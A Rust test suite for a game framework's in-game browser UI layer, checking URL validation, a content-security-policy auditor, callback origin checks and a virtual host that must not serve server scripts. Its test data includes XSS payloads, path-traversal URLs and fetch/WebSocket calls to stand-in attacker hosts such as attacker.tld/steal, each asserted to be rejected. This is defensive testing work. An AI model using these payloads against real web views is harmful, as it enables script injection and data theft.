use std::fs;

use americasm_nui::{
    ActiveNuiView, MAX_NUI_MESSAGE_BYTES, NuiBackendMode, NuiError, NuiManager, RpUiPolicyState,
    STRICT_NUI_CSP, VIRTUAL_HOST_ORIGIN, VirtualHostMapper, audit_nui_asset_csp, validate_nui_url,
};
use americasm_proto::ShopKind;
use americasm_resources::ResourceCatalog;

#[test]
fn strict_virtual_host_url_origin_and_csp_validation() {
    assert_eq!(
        validate_nui_url("https://americasm-nui.local/americasm-core-ui/ui/index.html"),
        Ok(("americasm-core-ui".to_owned(), "ui/index.html".to_owned()))
    );

    let forbidden_urls = [
        "http://americasm-nui.local/americasm-core-ui/ui/index.html",
        "https://evil.example.com/americasm-core-ui/ui/index.html",
        "file:///C:/Windows/win.ini",
        "javascript:alert(1)",
        "data:text/html,<script>alert(1)</script>",
        "https://americasm-nui.local/americasm-core-ui/../../bans.json",
        "https://americasm-nui.local/americasm-core-ui/%2e%2e/secret.lua",
        "https://user@americasm-nui.local/americasm-core-ui/ui/index.html",
    ];
    for bad in forbidden_urls {
        assert!(
            matches!(validate_nui_url(bad), Err(NuiError::ForbiddenUrl(_))),
            "expected ForbiddenUrl for '{bad}'"
        );
    }

    // CSP audit rejects inline <script>, inline onclick=, eval(, and external URLs!
    assert!(audit_nui_asset_csp("ui/index.html", "<script>alert(1)</script>").is_err());
    assert!(audit_nui_asset_csp("ui/index.html", "<button onclick=\"go()\">x</button>").is_err());
    assert!(audit_nui_asset_csp("ui/app.js", "eval('1+1')").is_err());
    assert!(audit_nui_asset_csp("ui/app.js", "fetch('https://attacker.tld/steal')").is_err());
    assert!(
        audit_nui_asset_csp(
            "ui/index.html",
            "<!doctype html><script src=\"https://americasm-nui.local/americasm-core-ui/ui/app.js\"></script>"
        )
        .is_ok()
    );
}

#[test]
fn nui_bridge_origin_xss_rp_lock_and_focus_routing() {
    let mut nui = NuiManager::new_headless();
    assert_eq!(nui.backend_mode(), NuiBackendMode::HeadlessFallback);
    assert!(nui.focus().should_pass_input_to_game());

    nui.register_nui_callback("chat:send", |payload| {
        Ok(format!(r#"{{"ok":true,"echoLen":{}}}"#, payload.len()))
    })
    .unwrap();
    nui.register_nui_callback("character:create", |_| Ok(r#"{"ok":true}"#.to_owned()))
        .unwrap();
    nui.register_nui_callback("shop:applyClothing", |_| Ok(r#"{"ok":true}"#.to_owned()))
        .unwrap();

    // Untrusted origin rejected!
    assert!(matches!(
        nui.dispatch_incoming_callback("https://evil.com", "chat:send", r#"{"msg":"hi"}"#),
        Err(NuiError::UntrustedOrigin(_))
    ));

    // XSS payload rejected!
    assert!(matches!(
        nui.dispatch_incoming_callback(
            VIRTUAL_HOST_ORIGIN,
            "chat:send",
            r#"{"msg":"<script>steal()</script>"}"#
        ),
        Err(NuiError::InvalidPayload(_))
    ));

    // Oversized payload rejected!
    let huge = format!(r#"{{"x":"{}"}}"#, "a".repeat(MAX_NUI_MESSAGE_BYTES));
    assert!(matches!(
        nui.dispatch_incoming_callback(VIRTUAL_HOST_ORIGIN, "chat:send", &huge),
        Err(NuiError::MessageTooLarge { .. })
    ));

    // Legitimate callback succeeds!
    let reply = nui
        .dispatch_incoming_callback(VIRTUAL_HOST_ORIGIN, "chat:send", r#"{"msg":"hello"}"#)
        .unwrap();
    assert!(reply.contains("\"ok\":true"));

    // First-login Character Creator allowed ONLY before character is locked!
    assert!(nui.open_view(ActiveNuiView::CharacterCreator).is_ok());
    assert!(nui.focus().should_route_keyboard_to_nui());
    assert!(nui.focus().should_route_mouse_to_nui());

    // Once server locks character -> Character Creator closes automatically & cannot reopen!
    nui.set_rp_policy(RpUiPolicyState {
        character_locked: true,
        active_shop_zone: None,
    });
    assert_eq!(nui.focus().active_view, ActiveNuiView::None);
    assert!(matches!(
        nui.open_view(ActiveNuiView::CharacterCreator),
        Err(NuiError::RpPolicyDenied(_))
    ));
    assert!(matches!(
        nui.dispatch_incoming_callback(VIRTUAL_HOST_ORIGIN, "character:create", r#"{}"#),
        Err(NuiError::RpPolicyDenied(_))
    ));

    // Clothing shop denied outside zone, allowed inside Clothing zone!
    assert!(matches!(
        nui.open_view(ActiveNuiView::ClothingShop),
        Err(NuiError::RpPolicyDenied(_))
    ));
    assert!(matches!(
        nui.dispatch_incoming_callback(VIRTUAL_HOST_ORIGIN, "shop:applyClothing", r#"{}"#),
        Err(NuiError::RpPolicyDenied(_))
    ));

    nui.set_rp_policy(RpUiPolicyState {
        character_locked: true,
        active_shop_zone: Some(("midtown_clothing_1".to_owned(), ShopKind::Clothing)),
    });
    assert!(nui.open_view(ActiveNuiView::ClothingShop).is_ok());
    assert!(matches!(
        nui.open_view(ActiveNuiView::BarberShop),
        Err(NuiError::RpPolicyDenied(_))
    ));
    assert!(
        nui.dispatch_incoming_callback(VIRTUAL_HOST_ORIGIN, "shop:applyClothing", r#"{"top":5}"#)
            .is_ok()
    );
}

#[test]
fn virtual_host_mapper_serves_only_nui_files_with_strict_csp() {
    let dir = std::env::temp_dir().join(format!(
        "americasm_nui_vhost_{}_{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    let mod_dir = dir.join("demo-ui");
    fs::create_dir_all(mod_dir.join("ui")).unwrap();
    fs::create_dir_all(mod_dir.join("server")).unwrap();
    fs::write(
        mod_dir.join("resource.toml"),
        r#"
[resource]
name = "demo-ui"
[scripts]
server = ["server/secret.lua"]
[nui]
page = "ui/index.html"
files = ["ui/index.html", "ui/app.js"]
"#,
    )
    .unwrap();
    fs::write(mod_dir.join("server/secret.lua"), "SECRET = 1\n").unwrap();
    fs::write(
        mod_dir.join("ui/index.html"),
        "<!doctype html><html></html>",
    )
    .unwrap();
    fs::write(mod_dir.join("ui/app.js"), "console.log('ok');").unwrap();

    let mut catalog = ResourceCatalog::new(&dir);
    catalog.refresh();
    catalog.start_with_deps("demo-ui").unwrap();

    let resp = VirtualHostMapper::resolve(
        &catalog,
        "https://americasm-nui.local/demo-ui/ui/index.html",
    )
    .expect("resolve NUI html");
    assert_eq!(resp.content_type, "text/html; charset=utf-8");
    assert_eq!(resp.csp_header, STRICT_NUI_CSP);

    // Server script MUST NOT be reachable via NUI virtual host!
    assert!(matches!(
        VirtualHostMapper::resolve(
            &catalog,
            "https://americasm-nui.local/demo-ui/server/secret.lua"
        ),
        Err(NuiError::AssetNotFound(_))
    ));

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn real_cta_core_ui_resource_passes_blake3_vhost_and_strict_csp_audit() {
    let manifest_dir = std::path::PathBuf::from(env!("CARGO_MANIFEST_DIR"));
    let resources_root = manifest_dir
        .parent()
        .and_then(|p| p.parent())
        .expect("workspace root")
        .join("resources");
    let mut catalog = ResourceCatalog::new(&resources_root);
    let (count, errs) = catalog.refresh();
    assert!(errs.is_empty(), "resource manifest errors: {errs:?}");
    assert!(
        count >= 2,
        "expected americasm-core-ui + americasm-freeroam-template"
    );

    catalog
        .start_with_deps("americasm-core-ui")
        .expect("start americasm-core-ui");

    for rel in ["ui/index.html", "ui/style.css", "ui/app.js"] {
        let url = format!("https://americasm-nui.local/americasm-core-ui/{rel}");
        let resp = VirtualHostMapper::resolve(&catalog, &url)
            .unwrap_or_else(|e| panic!("failed to resolve {url}: {e}"));
        assert_eq!(resp.csp_header, STRICT_NUI_CSP);
        assert_eq!(resp.blake3_hex.len(), 64);
        let text = std::str::from_utf8(&resp.body).expect("utf-8 NUI file");
        audit_nui_asset_csp(rel, text)
            .unwrap_or_else(|e| panic!("strict CSP audit failed on {rel}: {e}"));
        if rel == "ui/index.html" {
            assert!(text.contains("Create &amp; Lock Character"));
            assert!(text.contains("shop-clothing-fields"));
            assert!(text.contains("shop-barber-fields"));
            assert!(text.contains("view-browser"));
            assert!(text.contains("view-loading"));
            assert!(text.contains("view-chat"));
            assert!(text.contains("view-scoreboard"));
        }
    }

    // Client Lua script MUST NOT be exposed through the NUI virtual host!
    assert!(matches!(
        VirtualHostMapper::resolve(
            &catalog,
            "https://americasm-nui.local/americasm-core-ui/client/nui_bridge.lua"
        ),
        Err(NuiError::AssetNotFound(_))
    ));
}

#[test]
fn sec16_webview2_probe_ignores_relative_paths_and_non_system32_dlls() {
    assert!(!americasm_nui::probe_system32_dll_datafile(""));
    assert!(!americasm_nui::probe_system32_dll_datafile(
        "../WebView2Loader.dll"
    ));
    assert!(!americasm_nui::probe_system32_dll_datafile(
        r".\WebView2Loader.dll"
    ));
    assert!(!americasm_nui::probe_system32_dll_datafile(
        "C:\\Windows\\System32\\kernel32.dll"
    ));
    assert!(!americasm_nui::probe_system32_dll_datafile(
        "cta_nonexistent_planted_dll_12345.dll"
    ));
    #[cfg(windows)]
    assert!(americasm_nui::probe_system32_dll_datafile("kernel32.dll"));
}

#[test]
fn sec17_csp_auditor_rejects_lookalike_origin_svg_script_uppercase_html_and_vhost_enforces_audit() {
    // Lookalike origins & userinfo tricks MUST be rejected!
    for evil in [
        "fetch('https://americasm-nui.local.evil.com/steal')",
        "fetch('https://americasm-nui.local@evil.com/steal')",
        "fetch('https://americasm-nui.local:8443/steal')",
        "new WebSocket('wss://attacker.tld/ws')",
        "new WebSocket('ws://127.0.0.1:9999')",
        "fetch('//attacker.tld/exfil')",
        "setTimeout('alert(1)', 10)",
        "setInterval(\"evil()\", 100)",
        "new Function('return 1')()",
    ] {
        assert!(
            matches!(
                audit_nui_asset_csp("ui/app.js", evil),
                Err(NuiError::CspViolation { .. })
            ),
            "expected CspViolation for JS payload: {evil}"
        );
    }

    // Case-insensitive HTML/XHTML, arbitrary on*= handlers, srcdoc, inline script body, and SVG script MUST fail!
    for (file, markup) in [
        ("ui/INDEX.HTML", "<script>alert(1)</script>"),
        ("ui/page.XHTML", "<img src=x onfocus=\"alert(1)\">"),
        ("ui/index.html", "<div onanimationstart = \"pwn()\"></div>"),
        (
            "ui/index.html",
            "<iframe srcdoc=\"<script>alert(1)</script>\"></iframe>",
        ),
        ("ui/index.html", "<script src=\"//evil.tld/a.js\"></script>"),
        (
            "ui/index.html",
            "<script src=\"https://americasm-nui.local/mod/ui/a.js\">inlineBody()</script>",
        ),
        ("ui/icon.SVG", "<svg><script>alert(1)</script></svg>"),
        ("ui/icon.svg", "<svg onload=\"alert(1)\"></svg>"),
    ] {
        assert!(
            matches!(
                audit_nui_asset_csp(file, markup),
                Err(NuiError::CspViolation { .. })
            ),
            "expected CspViolation for '{file}': {markup}"
        );
    }

    // VirtualHostMapper::resolve MUST run audit_nui_asset_csp live before serving bytes & emit hardening headers!
    let dir = std::env::temp_dir().join(format!(
        "americasm_nui_sec17_{}_{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    let mod_dir = dir.join("sec17-ui");
    fs::create_dir_all(mod_dir.join("ui")).unwrap();
    fs::write(
        mod_dir.join("resource.toml"),
        r#"
[resource]
name = "sec17-ui"
[nui]
page = "ui/bad.HTML"
files = ["ui/bad.HTML", "ui/bad.svg", "ui/good.svg", "ui/good.html"]
"#,
    )
    .unwrap();
    fs::write(
        mod_dir.join("ui/bad.HTML"),
        "<img src=x onerror=\"alert(1)\">",
    )
    .unwrap();
    fs::write(
        mod_dir.join("ui/bad.svg"),
        "<svg><script>alert(1)</script></svg>",
    )
    .unwrap();
    fs::write(
        mod_dir.join("ui/good.svg"),
        "<svg xmlns=\"http://www.w3.org/2000/svg\"></svg>",
    )
    .unwrap();
    // Note: xmlns URLs in SVG would be external http://; keep clean static SVG without external URLs!
    fs::write(
        mod_dir.join("ui/good.svg"),
        "<svg viewBox=\"0 0 10 10\"><circle r=\"4\"/></svg>",
    )
    .unwrap();
    fs::write(
        mod_dir.join("ui/good.html"),
        "<!doctype html><html><body>OK</body></html>",
    )
    .unwrap();

    let mut catalog = ResourceCatalog::new(&dir);
    catalog.refresh();
    catalog.start_with_deps("sec17-ui").unwrap();

    assert!(matches!(
        VirtualHostMapper::resolve(&catalog, "https://americasm-nui.local/sec17-ui/ui/bad.HTML"),
        Err(NuiError::CspViolation { .. })
    ));
    assert!(matches!(
        VirtualHostMapper::resolve(&catalog, "https://americasm-nui.local/sec17-ui/ui/bad.svg"),
        Err(NuiError::CspViolation { .. })
    ));
    let svg_resp =
        VirtualHostMapper::resolve(&catalog, "https://americasm-nui.local/sec17-ui/ui/good.svg")
            .expect("clean svg resolves");
    assert_eq!(svg_resp.csp_header, americasm_nui::STRICT_SVG_NUI_CSP);
    assert_eq!(
        svg_resp.x_content_type_options,
        americasm_nui::NUI_X_CONTENT_TYPE_OPTIONS
    );
    assert_eq!(svg_resp.referrer_policy, americasm_nui::NUI_REFERRER_POLICY);

    let html_resp = VirtualHostMapper::resolve(
        &catalog,
        "https://americasm-nui.local/sec17-ui/ui/good.html",
    )
    .expect("clean html resolves");
    assert_eq!(html_resp.csp_header, STRICT_NUI_CSP);
    assert_eq!(html_resp.x_content_type_options, "nosniff");
    assert_eq!(html_resp.referrer_policy, "no-referrer");

    let _ = fs::remove_dir_all(&dir);
}
